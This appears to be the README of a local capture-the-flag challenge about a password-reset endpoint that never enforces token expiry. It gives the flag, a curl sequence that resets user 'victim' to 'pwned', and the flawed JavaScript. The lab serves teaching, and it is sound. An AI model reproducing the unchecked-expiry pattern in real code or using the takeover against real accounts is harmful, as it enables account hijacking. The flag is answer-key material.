# Password-Reset Logic Flaw — Medium

**Category:** 08-business-logic
**Flag:** `FLAG{password_reset_flaw_medium_ok}` (returned once the token has existed for more than a second)

## Objective

Replaying a used token is fixed now. How long does an unused one stay
valid?

## Run

```bash
./run.sh   # port 16502
```

## Curl

```bash
TOKEN=$(curl -s -X POST http://localhost:16502/api/reset/request -H 'Content-Type: application/json' -d '{"username":"victim"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
sleep 2
curl -s -X POST http://localhost:16502/api/reset/confirm -H 'Content-Type: application/json' -d "{\"token\":\"$TOKEN\",\"newPassword\":\"pwned\"}"
```

## The Bug

```js
const ageMs = Date.now() - entry.issuedAt;   // 🚨 computed, but never checked against a max age
users[entry.username].password = String(newPassword || '');
```

There's no ceiling anywhere in the confirm flow — a token issued two
seconds ago and one issued two months ago are accepted identically. A
leaked reset email from months back would still work, forever, as long
as nobody happened to use it first.
